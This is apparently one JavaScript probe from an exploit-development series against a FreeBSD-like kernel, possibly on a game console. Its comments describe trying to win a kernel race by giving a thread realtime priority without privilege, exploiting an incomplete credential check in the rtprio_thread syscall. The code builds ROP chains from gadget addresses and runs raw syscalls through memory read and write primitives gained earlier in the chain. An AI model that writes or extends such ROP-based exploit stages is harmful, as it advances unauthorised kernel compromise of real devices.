// probe119 — can a thread set itself to realtime priority without privilege?
//
// probe118 showed the kevent waiter runs only after the shutdown syscall
// returns (tsB ~ tsA + 5.4us): the wake is serialized on the waker's CPU.
// Affinity is immutable (probe116/117). The remaining lever is thread
// priority: a realtime woken thread preempts the running kernel thread at the
// next preemption point, even on the same CPU.
//
// rtprio_thread(466) handler: func 1 copies a 4-byte {u16 type,u16 prio} and
// 0x806a914c/0x806a925f only run the cred check for type 3 (FIFO). This probe
// tries type 0 (REALTIME) prio 10, reads it back with func 0, then restores
// type 1 (NORMAL) prio 0.
function poc_run() {
  const t = native_context.targets;
  const backing = native_context.stage.backing;
  const m = (n) => {
    const p = malloc(n);
    for (let i = 0; i < n; i++) write8(p + i, 0);
    return p;
  };
  const rtp = m(4);
  const out1 = m(4);
  const out2 = m(4);

  const calls = [];
  const nextSlot = () => backing + RESULT_OFF + (calls.length + 1) * 8;
  const rawRt = (fn, ptr, tag) => {
    const self = nextSlot();
    calls.push({
      raw: [
        t.pop_rax, 466,
        t.pop_rdi, fn,
        t.pop_rsi, 0, // lwpid 0 = self
        t.pop_rdx, ptr,
        t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0,
        t.syscall_wrapper,
        t.pop_rdi, self, t.store_rax,
      ],
      tag,
    });
  };

  // set REALTIME prio 10
  write16(rtp, 0);
  write16(rtp + 2, 10);
  rawRt(1, rtp, 'set_rt');
  rawRt(0, out1, 'get_rt');

  // restore NORMAL prio 0
  write16(rtp, 1);
  write16(rtp + 2, 0);
  rawRt(1, rtp, 'set_normal');
  rawRt(0, out2, 'get_normal');

  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });
  globalThis.PROBE_OUTPUTS = [
    { tag: 'rtp', addr: rtp, length: 4 },
    { tag: 'out1', addr: out1, length: 4 },
    { tag: 'out2', addr: out2, length: 4 },
  ];
  return calls;
}
